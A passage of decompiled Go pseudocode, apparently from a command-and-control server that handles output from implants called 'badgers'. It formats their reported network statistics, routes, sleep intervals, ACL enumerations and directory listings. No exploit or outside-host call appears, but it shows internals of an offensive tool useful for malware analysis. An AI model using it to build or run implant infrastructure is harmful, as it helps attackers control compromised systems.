          v2435 = runtime.concatstring2(0, v2292, v2040, v2434._0, v2434._1);
          v1749 = v2435._0;
          v1750 = v2435._1;
        }
        else
        {
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sWinsProxyEnabl;
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = &off_9111B0;
          v2436 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
          v2437 = runtime.concatstring2(0, v2292, v2040, v2436._0, v2436._1);
          v1749 = v2437._0;
          v1750 = v2437._1;
        }
        v2040 = v1750;
        v2292 = v1749;
        if ( *(_QWORD *)(v2231 + 104) == 1 && **(_BYTE **)(v2231 + 96) == 48 )
        {
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sNetbiosResolut;
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = &off_9111A0;
          v2438 = fmt.Sprintf("[+] %-50s: %s\n\n", 15, &v2357, 2, 2);
          v2439 = runtime.concatstring2(0, v2292, v2040, v2438._0, v2438._1);
          v1744 = (const char *)v2439._0;
          a2 = v2439._1;
        }
        else
        {
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sNetbiosResolut;
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = &off_9111B0;
          v2440 = fmt.Sprintf("[+] %-50s: %s\n\n", 15, &v2357, 2, 2);
          v2441 = runtime.concatstring2(0, v2292, v2040, v2440._0, v2440._1);
          v1744 = (const char *)v2441._0;
          a2 = v2441._1;
        }
      }
      else
      {
        a2 = 25;
        v1744 = "[*] Network Statistics:\n\n";
      }
      if ( v1913 < 2 )
        goto LABEL_1277;
      v16 = v1913 - 1;
      v2081 = v1913 - 1;
      ii = 0;
      while ( 1 )
      {
        if ( ii >= v16 )
          goto LABEL_1277;
        len = a2;
        v2348 = v1744;
        v1978 = ii;
        v3441 = strings.Split(*(_QWORD *)(16 * ii + v2220 + 16), *(_QWORD *)(16 * ii + v2220 + 24), &unk_84BFBA, 1);
        if ( v3441._1 == 0 )
          runtime.panicIndex(0, 0, 0);
        v2082 = v3441._1;
        v2343 = (_QWORD *)v3441._0;
        v3442 = strings.Split(*(_QWORD *)v3441._0, *(_QWORD *)(v3441._0 + 8LL), &unk_910A68, 1);
        if ( (__int64)v3442._1 < 3 )
        {
          a2 = len;
          v1744 = v2348;
          goto LABEL_2332;
        }
        v1938 = v3442._1;
        v1939 = v1724;
        v2235 = v3442._0;
        v1725 = *(_QWORD *)(v3442._0 + 8LL);
        v1726 = *(_BYTE **)v3442._0;
        if ( v1725 != 1 )
          break;
        switch ( *v1726 )
        {
          case '1':
            v1727 = 5;
            v1728 = "Other<F1>;<F2>;<F3>;<F4>;<F5>;<F6>;<F7>;<F8>;<F9>;";
            break;
          case '6':
            v1727 = 8;
            v1728 = "Ethernet";
            break;
          case '9':
            v1727 = 9;
            v1728 = "TokenRing";
            break;
          default:
            goto LABEL_2320;
        }
LABEL_2331:
        v2357 = 0;
        v2358 = 0;
        v1729 = runtime.convTstring(v1728, v1727);
        *(_QWORD *)&v2357 = &RTYPE_string;
        *((_QWORD *)&v2357 + 1) = v1729;
        v1730 = runtime.convTstring(*(_QWORD *)(v2235 + 16), *(_QWORD *)(v2235 + 24));
        *(_QWORD *)&v2358 = &RTYPE_string;
        *((_QWORD *)&v2358 + 1) = v1730;
        v3230 = fmt.Sprintf("[+] %-50s: %s\n", 14, &v2357, 2, 2);
        v3231 = runtime.concatstring2(0, v2348, len, v3230._0, v3230._1);
        v2292 = v3231._0;
        v2040 = v3231._1;
        v3232 = strings.Join(v2235 + 32, v1938 - 2, v1939 - 2, &unk_910A68, 1);
        v2358 = 0;
        *(_QWORD *)&v2357 = &RTYPE_string;
        *((_QWORD *)&v2357 + 1) = &sDescription_0;
        v1731 = runtime.convTstring(v3232._0, v3232._1);
        *(_QWORD *)&v2358 = &RTYPE_string;
        *((_QWORD *)&v2358 + 1) = v1731;
        v3233 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
        v3234 = runtime.concatstring2(0, v2292, v2040, v3233._0, v3233._1);
        v1744 = (const char *)v3234._0;
        a2 = v3234._1;
LABEL_2332:
        if ( v2082 > 1 )
        {
          v2084 = a2;
          v2346 = v1744;
          v3443 = strings.Split(v2343[2], v2343[3], &unk_84BFBA, 1);
          if ( v3443._1 != 0 )
          {
            v3444 = strings.Split(*(_QWORD *)v3443._0, *(_QWORD *)(v3443._0 + 8LL), &unk_910A68, 1);
            if ( (__int64)v3444._1 >= 8 )
            {
              v2344 = v3444._0;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_910F80;
              v1732 = runtime.convTstring(*(_QWORD *)v3444._0, *(_QWORD *)(v3444._0 + 8LL));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1732;
              v3235 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
              v3236 = runtime.concatstring2(0, v2346, v2084, v3235._0, v3235._1);
              v2292 = v3236._0;
              v2040 = v3236._1;
              if ( *(_QWORD *)(v2344 + 24) == 1 && **(_BYTE **)(v2344 + 16) == 48 )
              {
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_9111E0;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &off_9111A0;
                v3237 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
                v3238 = runtime.concatstring2(0, v2292, v2040, v3237._0, v3237._1);
                v1790 = v3238._0;
                v1791 = v3238._1;
              }
              else
              {
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_9111E0;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &off_9111B0;
                v3239 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
                v3240 = runtime.concatstring2(0, v2292, v2040, v3239._0, v3239._1);
                v1790 = v3240._0;
                v1791 = v3240._1;
              }
              v2040 = v1791;
              v2292 = v1790;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_9111F0;
              v1733 = runtime.convTstring(*(_QWORD *)(v2344 + 32), *(_QWORD *)(v2344 + 40));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1733;
              v3241 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
              v3242 = runtime.concatstring2(0, v2292, v2040, v3241._0, v3241._1);
              v2292 = v3242._0;
              v2040 = v3242._1;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_911200;
              v1734 = runtime.convTstring(*(_QWORD *)(v2344 + 48), *(_QWORD *)(v2344 + 56));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1734;
              v3243 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
              v3244 = runtime.concatstring2(0, v2292, v2040, v3243._0, v3243._1);
              v2292 = v3244._0;
              v2040 = v3244._1;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_911210;
              v1735 = runtime.convTstring(*(_QWORD *)(v2344 + 64), *(_QWORD *)(v2344 + 72));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1735;
              v3245 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
              v3246 = runtime.concatstring2(0, v2292, v2040, v3245._0, v3245._1);
              v2292 = v3246._0;
              v2040 = v3246._1;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sDhcpServer;
              v1736 = runtime.convTstring(*(_QWORD *)(v2344 + 80), *(_QWORD *)(v2344 + 88));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1736;
              v3247 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
              v3248 = runtime.concatstring2(0, v2292, v2040, v3247._0, v3247._1);
              v2292 = v3248._0;
              v2040 = v3248._1;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sPrimaryWinsSer;
              v1737 = runtime.convTstring(*(_QWORD *)(v2344 + 96), *(_QWORD *)(v2344 + 104));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1737;
              v3249 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
              v3250 = runtime.concatstring2(0, v2292, v2040, v3249._0, v3249._1);
              v2292 = v3250._0;
              v2040 = v3250._1;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sSecondaryWinsS;
              v1738 = runtime.convTstring(*(_QWORD *)(v2344 + 112), *(_QWORD *)(v2344 + 120));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1738;
              v3251 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
              v3252 = runtime.concatstring2(0, v2292, v2040, v3251._0, v3251._1);
              v1744 = (const char *)v3252._0;
              a2 = v3252._1;
            }
            else
            {
              a2 = v2084;
              v1744 = v2346;
            }
            if ( v2082 >= 4 )
            {
              v2083 = a2;
              v2345 = v1744;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sLeaseObtained;
              v1739 = runtime.convTstring(v2343[4], v2343[5]);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1739;
              v3253 = fmt.Sprintf("  - %-50s: %s\n", 14, &v2357, 2, 2);
              v3254 = runtime.concatstring2(0, v2345, v2083, v3253._0, v3253._1);
              v2292 = v3254._0;
              v2040 = v3254._1;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sLeaseExpires;
              v1740 = runtime.convTstring(v2343[6], v2343[7]);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1740;
              v3255 = fmt.Sprintf("  - %-50s: %s\n\n", 15, &v2357, 2, 2);
              v3256 = runtime.concatstring2(0, v2292, v2040, v3255._0, v3255._1);
              v1744 = (const char *)v3256._0;
              a2 = v3256._1;
            }
          }
          else
          {
            a2 = v2084;
            v1744 = v2346;
          }
        }
        ii = v1978 + 1;
        v16 = v2081;
      }
LABEL_2320:
      if ( v1725 == 2 )
      {
        switch ( *(_WORD *)v1726 )
        {
          case 0x3332:
            v1727 = 3;
            v1728 = (char *)&unk_84C177;
            break;
          case 0x3432:
            v1727 = 8;
            v1728 = "Loopback";
            break;
          case 0x3832:
            v1727 = 8;
            v1728 = "ATM Slip";
            break;
          case 0x3137:
            v1727 = 20;
            v1728 = "IEEE 802.11 Wireless";
            break;
          default:
            v1727 = 0;
            v1728 = nullptr;
            break;
        }
      }
      else
      {
        v1727 = 0;
        v1728 = nullptr;
      }
      goto LABEL_2331;
    case 6868LL:
      if ( a7 > 1 )
      {
        v2369[0] = &RTYPE_string;
        v2369[1] = &sNetworkDestina;
        v2369[2] = &RTYPE_string;
        v2369[3] = &off_9112E0;
        v2369[4] = &RTYPE_string;
        v2369[5] = &off_911210;
        v2369[6] = &RTYPE_string;
        v2369[7] = &off_9112F0;
        v2369[8] = &RTYPE_string;
        v2369[9] = &off_911300;
        v2442 = fmt.Sprintf("%-21s%-17s%-17s%-11s%-10s", 25, v2369, 5, 5);
        v2443 = runtime.concatstring3(
                  0,
                  "[*] Routes:\n\n",
                  13,
                  v2442._0,
                  v2442._1,
                  "\n=========================================================================\n",
                  75);
        v2289 = (const char *)v2443._0;
        v2037 = v2443._1;
        v3437 = strings.Split(v2396, v2398, unk_90EFF0, 1);
        cap = v3437._0;
        a2 = v3437._1;
        v1911 = v3437._1;
        v2217 = v3437._0;
        ii = 0;
        v17 = v2037;
        k = v2289;
        while ( a2 > ii )
        {
          v2037 = v17;
          v2289 = k;
          v1976 = ii;
          v3438 = strings.Split(*(_QWORD *)(16 * ii + cap), *(_QWORD *)(16 * ii + cap + 8), &unk_910A68, 1);
          if ( (__int64)v3438._1 >= 5 )
          {
            v2150 = (_QWORD *)v3438._0;
            memset(v2369, 0, sizeof(v2369));
            v1719 = runtime.convTstring(*(_QWORD *)v3438._0, *(_QWORD *)(v3438._0 + 8LL));
            v2369[0] = &RTYPE_string;
            v2369[1] = v1719;
            v1720 = runtime.convTstring(v2150[2], v2150[3]);
            v2369[2] = &RTYPE_string;
            v2369[3] = v1720;
            v1721 = runtime.convTstring(v2150[4], v2150[5]);
            v2369[4] = &RTYPE_string;
            v2369[5] = v1721;
            v1722 = runtime.convTstring(v2150[6], v2150[7]);
            v2369[6] = &RTYPE_string;
            v2369[7] = v1722;
            v1723 = runtime.convTstring(v2150[8], v2150[9]);
            v2369[8] = &RTYPE_string;
            v2369[9] = v1723;
            v3228 = fmt.Sprintf("%-21s%-17s%-17s%-11s%-10s\n", 26, v2369, 5, 5);
            v3229 = runtime.concatstring2(0, v2289, v2037, v3228._0, v3228._1);
            v1718 = (const char *)v3229._0;
            v1717 = v3229._1;
          }
          else
          {
            v1717 = v2037;
            v1718 = v2289;
          }
          ii = v1976 + 1;
          v17 = v1717;
          k = v1718;
          cap = v2217;
          a2 = v1911;
        }
        goto LABEL_1859;
      }
      goto LABEL_1046;
    case 10529LL:
      if ( a7 > 1 )
      {
        v3431 = strings.Split(a6, a7, &unk_910A68, 1);
        LODWORD(a2) = v3431._1;
        v2208 = (_QWORD *)v3431._0;
        if ( v3431._1 == 1 )
        {
          main.addToBadgerMeta(
            (__int64)v2392,
            v2394,
            (__int64)"sleep",
            5,
            *(_QWORD *)v3431._0,
            *(_QWORD *)(v3431._0 + 8LL));
          v2354 = runtime.concatstring2(0, "[*] Sleep Interval: ", 20, *v2208, v2208[1]);
          runtime.deferreturn(v2354._0, v2354._1, v29, v30, v31, v32, v33, v34, v35);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        }
        if ( v3431._1 == 2 )
        {
          v2444 = runtime.concatstring3(
                    0,
                    *(_QWORD *)v3431._0,
                    *(_QWORD *)(v3431._0 + 8LL),
                    &unk_90EFD8,
                    1,
                    *(_QWORD *)(v3431._0 + 16LL),
                    *(_QWORD *)(v3431._0 + 24LL));
          main.addToBadgerMeta((__int64)v2392, v2394, (__int64)"sleep", 5, v2444._0, v2444._1);
          v2354 = runtime.concatstring4(
                    0,
                    "[*] Sleep Interval: ",
                    20,
                    *v2208,
                    v2208[1],
                    &unk_90EFD8,
                    1,
                    v2208[2],
                    v2208[3]);
          runtime.deferreturn(v2354._0, v2354._1, v22, v23, v24, v25, v26, v27, v28);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        }
      }
      goto LABEL_1046;
    case 11247LL:
      if ( a7 == 0 )
      {
        v2354._0 = "[-] No response from acl request";
        v2354._1 = 32;
        runtime.deferreturn(
          (unsigned int)"[-] No response from acl request",
          a2,
          11247,
          a4,
          (_DWORD)k,
          a6,
          0,
          (_DWORD)a8,
          a9);
        result._1 = v2354._1;
        result._0 = v2354._0;
        return result;
      }
      memset(v2362, 0, sizeof(v2362));
      v18 = runtime.makemap(&`RTYPE_map[int64]string`, 36, v2362);
      v2300 = v18;
      v19 = 0;
      while ( v19 < 36 )
      {
        v2086 = v19;
        v1692 = qword_91C328[v19];
        v1693 = v19;
        len = sContainerInher[v1693].len;
        str = sContainerInher[v1693].str;
        v1694 = (void **)runtime.mapassign_fast64(&`RTYPE_map[int64]string`, v18, v1692);
        v1694[1] = (void *)len;
        if ( dword_B89DB0 != 0 )
        {
          v1696 = runtime.gcWriteBarrier2();
          v1695 = str;
          *v1696 = str;
          v1696[1] = *v1694;
        }
        else
        {
          v1695 = str;
        }
        *v1694 = v1695;
        v19 = v2086 + 1;
        v18 = v2300;
      }
      v3432 = strings.Split(v2396, v2398, unk_90EFF0, 1);
      if ( v3432._1 == 0 )
        runtime.panicIndex(0, 0, 0);
      v1918 = v1697;
      v2169 = v3432._0;
      v1878 = (_BYTE *)v3432._1;
      v3217 = runtime.concatstring3(
                0,
                "[+] Enumerating ACLs on Object: \"",
                33,
                *(_QWORD *)v3432._0,
                *(_QWORD *)(v3432._0 + 8LL),
                &unk_84C021,
                2);
      v1744 = (const char *)v3217._0;
      a2 = v3217._1;
      v1698 = v2169 + (((1 - v1918) >> 63) & 0x10);
      v2169 = v1698;
      a8 = --v1878;
      ii = 0;
LABEL_2266:
      if ( ii >= (__int64)a8 )
        goto LABEL_1277;
      v2008 = a2;
      v2260 = v1744;
      v1985 = ii;
      v3433 = strings.Split(*(_QWORD *)(16 * ii + v1698), *(_QWORD *)(16 * ii + v1698 + 8), &unk_84BFBA, 1);
      if ( (__int64)v3433._1 <= 1 )
      {
        a2 = v2008;
        v1744 = v2260;
        goto LABEL_2265;
      }
      v2128 = v3433._0;
      v3434 = strings.Split(*(_QWORD *)v3433._0, *(_QWORD *)(v3433._0 + 8LL), &unk_910A68, 1);
      if ( (__int64)v3434._1 < 2 )
      {
        a2 = v2008;
        v1744 = v2260;
        goto LABEL_2265;
      }
      if ( *(_QWORD *)(v3434._0 + 8LL) == 2 )
      {
        if ( **(_WORD **)v3434._0 == 16705 )
        {
          v3218 = strings.Join(v3434._0 + 16LL, v3434._1 - 1LL, v1699 - 1, &unk_910A68, 1);
          v2355 = 0;
          v1702 = runtime.convTstring(v3218._0, v3218._1);
          *(_QWORD *)&v2355 = &RTYPE_string;
          *((_QWORD *)&v2355 + 1) = v1702;
          v3219 = fmt.Sprintf("  - %s:", 7, &v2355, 1, 1);
          v3220 = runtime.concatstring2(0, v2260, v2008, v3219._0, v3219._1);
          v1701 = (const char *)v3220._0;
          v1700 = v3220._1;
        }
        else
        {
          v1700 = v2008;
          v1701 = v2260;
        }
      }
      else
      {
        v1700 = v2008;
        v1701 = v2260;
      }
      v2008 = v1700;
      v2260 = v1701;
      v3435 = strings.Split(*(_QWORD *)(v2128 + 16), *(_QWORD *)(v2128 + 24), &unk_910A68, 1);
      v1807 = v3435._0;
      v1808 = v3435._1;
      v1848 = v3435._1;
      v2127 = v3435._0;
      v1703 = 0;
      v1704 = v2008;
      v1705 = v2260;
      v1706 = 0;
      v1707 = 0;
      while ( 1 )
      {
        if ( v1808 <= v1703 )
        {
          if ( v1706 != 0 )
          {
            v1708 = strings.TrimRight(1, v1705, v1704, &unk_90EFE0);
            v3221 = runtime.concatstring2(0, v1708, v1709, &unk_84C023, 2);
            v1744 = (const char *)v3221._0;
            a2 = v3221._1;
          }
          else
          {
            v3222 = runtime.concatstring2(0, v1705, v1704, unk_90EFF0, 1);
            v1744 = (const char *)v3222._0;
            a2 = v3222._1;
          }
LABEL_2265:
          ii = v1985 + 1;
          v1698 = v2169;
          a8 = v1878;
          goto LABEL_2266;
        }
        v2008 = v1704;
        v2260 = v1705;
        v1952 = v1703;
        v1813 = v1706;
        v1812 = v1707;
        v3223 = strconv.ParseInt(*(_QWORD *)(16 * v1703 + v1807), *(_QWORD *)(16 * v1703 + v1807 + 8), 16, 64);
        if ( v3223._1 != 0 )
        {
          v1710 = v2008;
          v1711 = v1813;
          v1712 = v2260;
        }
        else
        {
          v1983 = v3223._0;
          v3436 = runtime.mapaccess2_fast64(&`RTYPE_map[int64]string`, v2300, v3223._0);
          if ( v3436._1 != 0 )
          {
            if ( v1983 == 175 )
            {
              v1710 = v2008;
              v1711 = v1813;
              v1712 = v2260;
              v1713 = 0;
              goto LABEL_2281;
            }
            if ( v1983 == 190 )
            {
              v1710 = v2008;
              v1711 = v1813;
              v1712 = v2260;
              v1713 = 1;
              goto LABEL_2281;
            }
            v1714 = *(_QWORD *)v3436._0;
            if ( v1983 < 192 )
            {
              v3227 = runtime.concatstring2(0, v2260, v2008, v1714, *(_QWORD *)(v3436._0 + 8LL));
              v1712 = (const char *)v3227._0;
              v1710 = v3227._1;
              v1711 = v1813;
            }
            else
            {
              v2046 = *(_QWORD *)(v3436._0 + 8LL);
              v2299 = v1714;
              if ( v1813 != 0 )
              {
                v1715 = v2008;
                v1716 = v2260;
              }
              else if ( v1812 != 0 )
              {
                v3224 = runtime.concatstring2(0, v2260, v2008, "[ALLOW:", 7);
                v1716 = (const char *)v3224._0;
                v1715 = v3224._1;
              }
              else
              {
                v3225 = runtime.concatstring2(0, v2260, v2008, "[DENY:", 6);
                v1716 = (const char *)v3225._0;
                v1715 = v3225._1;
              }
              v3226 = runtime.concatstring3(0, v1716, v1715, v2299, v2046, &unk_90EFE0, 1);
              v1712 = (const char *)v3226._0;
              v1710 = v3226._1;
              v1711 = 1;
            }
          }
          else
          {
            v1710 = v2008;
            v1711 = v1813;
            v1712 = v2260;
          }
        }
        v1713 = v1812;
LABEL_2281:
        v1705 = v1712;
        v1706 = v1711;
        v1707 = v1713;
        v1807 = v2127;
        v1703 = v1952 + 1;
        v1704 = v1710;
        v1808 = v1848;
      }
    case 12810LL:
      if ( a7 != 0 )
      {
        v3428 = strings.Split(a6, a7, &unk_84BFBA, 1);
        if ( v3428._1 == 0 )
          runtime.panicIndex(0, 0, 0);
        v1929 = v36;
        v2207 = v3428._0;
        v1904 = v3428._1;
        v2445 = runtime.concatstring3(
                  v2094,
                  "[*] Listing ",
                  12,
                  *(_QWORD *)v3428._0,
                  *(_QWORD *)(v3428._0 + 8LL),
                  &unk_84C186,
                  3);
        v2236 = v2445._0;
        v1940 = v2445._1;
        *(_QWORD *)&v2363 = &RTYPE_string;
        *((_QWORD *)&v2363 + 1) = &sDateModified;
        *(_QWORD *)&v2364 = &RTYPE_string;
        *((_QWORD *)&v2364 + 1) = &off_910E90;
        *(_QWORD *)&v2365 = &RTYPE_string;
        *((_QWORD *)&v2365 + 1) = &sSizeBytes;
        *(_QWORD *)&v2366 = &RTYPE_string;
        *((_QWORD *)&v2366 + 1) = &sFileDirectoryN;
        v2446 = fmt.Sprintf("%-18s| %-6s| %-20s| %s", 22, &v2363, 4, 4);
        v2447 = runtime.concatstring2(
                  0,
                  v2446._0,
                  v2446._1,
                  "\n========================================================================\n",
                  74);
        v2117 = v2447._0;
        v1838 = v2447._1;
        v2448 = strings.Join(v2207 + (((1 - v1929) >> 63) & 0x10uLL), v1904 - 1, v1929 - 1, &unk_84BFBA, 1);
        v3429 = strings.Split(v2448._0, v2448._1, unk_90EFF0, 1);
        v1805 = v3429._0;
        v1806 = v3429._1;
        v1904 = v3429._1;
        v2207 = v3429._0;
        v38 = 0;
        v39 = 0;
        v40 = 0;
        v41 = 0;
        v42 = 0;
        v43 = 0;
        v44 = 0;
        while ( 1 )
        {
          if ( v1806 <= v38 )
          {
            if ( v41 > 1 )
            {
              v2371[0] = v2236;
              v2371[1] = v1940;
              v2371[2] = v2117;
              v2371[3] = v1838;
              v2371[4] = v43;
              v2371[5] = v41;
              v2371[6] = &unk_84C015;
              v2371[7] = 2;
              v2371[8] = v44;
              v2371[9] = v42;
              v2371[10] = v40;
              v2371[11] = v39;
              v2354 = runtime.concatstrings(0, v2371, 6, 6);
              runtime.deferreturn(v2354._0, v2354._1, v1685, v1686, v1687, v1688, v1689, v1690, v1691);
              result._1 = v2354._1;
              result._0 = v2354._0;
            }
            else if ( v42 <= 1 && v39 <= 1 )
            {
              v2354._0 = "[*] Empty directory";
              v2354._1 = 19;
              runtime.deferreturn((unsigned int)"[*] Empty directory", v1806, v38, v41, v40, v42, v43, v44, v37);
              result._1 = v2354._1;
              result._0 = v2354._0;
            }
            else
            {
              v2354 = runtime.concatstring3(0, v2236, v1940, v44, v42, v40, v39);
              runtime.deferreturn(v2354._0, v2354._1, v1678, v1679, v1680, v1681, v1682, v1683, v1684);
              result._1 = v2354._1;
              result._0 = v2354._0;
            }
            return result;
          }
          v2047 = v39;
          v2302 = v40;
          v2048 = v42;
          v2303 = v44;
          v2284 = v43;
          v2032 = v41;
          v1972 = v38;
          v3430 = strings.Split(*(_QWORD *)(16 * v38 + v1805), *(_QWORD *)(16 * v38 + v1805 + 8), &unk_84BFBA, 1);
          v2315 = (_QWORD *)v3430._0;
          if ( v3430._1 == 3 )
            break;
          if ( v3430._1 == 4 )
          {
            if ( *(_QWORD *)(v3430._0 + 24LL) == 2 )
            {
              if ( **(_WORD **)(v3430._0 + 16LL) == 16706 )
              {
                v2363 = 0;
                v2364 = 0;
                v2365 = 0;
                v2366 = 0;
                v1675 = runtime.convTstring(*(_QWORD *)v3430._0, *(_QWORD *)(v3430._0 + 8LL));
                *(_QWORD *)&v2363 = &RTYPE_string;
                *((_QWORD *)&v2363 + 1) = v1675;
                *(_QWORD *)&v2364 = &RTYPE_string;
                *((_QWORD *)&v2364 + 1) = &off_9114A0;
                v1676 = runtime.convTstring(v2315[6], v2315[7]);
                *(_QWORD *)&v2365 = &RTYPE_string;
                *((_QWORD *)&v2365 + 1) = v1676;
                v1677 = runtime.convTstring(v2315[4], v2315[5]);
                *(_QWORD *)&v2366 = &RTYPE_string;
                *((_QWORD *)&v2366 + 1) = v1677;
                v3215 = fmt.Sprintf("%-18s| %-6s| %-20s| %s\n", 23, &v2363, 4, 4);
                v3216 = runtime.concatstring2(0, v2284, v2032, v3215._0, v3215._1);
                v1674 = v3216._0;
                v1673 = v3216._1;
              }
              else
              {
                v1673 = v2032;
                v1674 = v2284;
              }
            }
            else
            {
              v1673 = v2032;
              v1674 = v2284;
            }
          }
          else
          {
            v1673 = v2032;
            v1674 = v2284;
          }
          v1671 = v1673;
          v1667 = v2048;
          v1672 = v1674;
          v1662 = v2302;
          v1668 = v2303;
          v1661 = v2047;
LABEL_2229:
          v37 = v1972 + 1;
          v42 = v1667;
          v43 = v1672;
          v44 = v1668;
          v38 = v1972 + 1;
          v39 = v1661;
          v41 = v1671;
          v1806 = v1904;
          v40 = v1662;
          v1805 = v2207;
        }
        if ( *(_QWORD *)(v3430._0 + 24LL) == 2 )
        {
          v1660 = *(_WORD **)(v3430._0 + 16LL);
          switch ( *v1660 )
          {
            case 0x4141:
              v2363 = 0;
              v2364 = 0;
              v2365 = 0;
              v2366 = 0;
              v1669 = runtime.convTstring(*(_QWORD *)v3430._0, *(_QWORD *)(v3430._0 + 8LL));
              *(_QWORD *)&v2363 = &RTYPE_string;
              *((_QWORD *)&v2363 + 1) = v1669;
              *(_QWORD *)&v2364 = &RTYPE_string;
              *((_QWORD *)&v2364 + 1) = &off_911460;
              *(_QWORD *)&v2365 = &RTYPE_string;
              *((_QWORD *)&v2365 + 1) = &off_911470;
              v1670 = runtime.convTstring(v2315[4], v2315[5]);
              *(_QWORD *)&v2366 = &RTYPE_string;
              *((_QWORD *)&v2366 + 1) = v1670;
              v3213 = fmt.Sprintf("%-18s| %-6s| %-20s| %s\n", 23, &v2363, 4, 4);
              v3214 = runtime.concatstring2(0, v2284, v2032, v3213._0, v3213._1);
              v1667 = v2048;
              v1668 = v2303;
              v1671 = v3214._1;
              v1672 = v3214._0;
              v1661 = v2047;
              v1662 = v2302;
              goto LABEL_2229;
            case 0x4241:
              v2360 = 0;
              v2361 = 0;
              *(_QWORD *)&v2359 = &RTYPE_string;
              *((_QWORD *)&v2359 + 1) = &sErrorReadingDi;
              v1665 = runtime.convTstring(*(_QWORD *)v3430._0, *(_QWORD *)(v3430._0 + 8LL));
              *(_QWORD *)&v2360 = &RTYPE_string;
              *((_QWORD *)&v2360 + 1) = v1665;
              v1666 = runtime.convTstring(v2315[4], v2315[5]);
              *(_QWORD *)&v2361 = &RTYPE_string;
              *((_QWORD *)&v2361 + 1) = v1666;
              v3211 = fmt.Sprintf("[-] %-30s: %-10s => '%s'\n", 25, &v2359, 3, 3);
              v3212 = runtime.concatstring2(0, v2303, v2048, v3211._0, v3211._1);
              v1667 = v3212._1;
              v1668 = v3212._0;
              v1661 = v2047;
              v1662 = v2302;
LABEL_2242:
              v1671 = v2032;
              v1672 = v2284;
              goto LABEL_2229;
            case 0x4242:
              v2360 = 0;
              v2361 = 0;
              *(_QWORD *)&v2359 = &RTYPE_string;
              *((_QWORD *)&v2359 + 1) = &sErrorReadingFi;
              v1663 = runtime.convTstring(*(_QWORD *)v3430._0, *(_QWORD *)(v3430._0 + 8LL));
              *(_QWORD *)&v2360 = &RTYPE_string;
              *((_QWORD *)&v2360 + 1) = v1663;
              v1664 = runtime.convTstring(v2315[4], v2315[5]);
              *(_QWORD *)&v2361 = &RTYPE_string;
              *((_QWORD *)&v2361 + 1) = v1664;
              v3209 = fmt.Sprintf("[-] %-30s: %-10s => '%s'\n", 25, &v2359, 3, 3);
              v3210 = runtime.concatstring2(0, v2302, v2047, v3209._0, v3209._1);
              v1662 = v3210._0;
              v1661 = v3210._1;
              break;
            default:
              v1661 = v2047;
              v1662 = v2302;
              break;
          }
        }
        else
        {
          v1661 = v2047;
          v1662 = v2302;
        }
        v1667 = v2048;
        v1668 = v2303;
        goto LABEL_2242;
      }
LABEL_900:
      v2354._0 = "ignore";
      v2354._1 = 6;
      runtime.deferreturn((unsigned int)"ignore", a2, ii, a4, (_DWORD)k, a6, 0, (_DWORD)a8, a9);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    case 12873LL:
      if ( a7 > 1 )
      {
        v3427 = strings.Split(a6, a7, unk_90EFF0, 1);
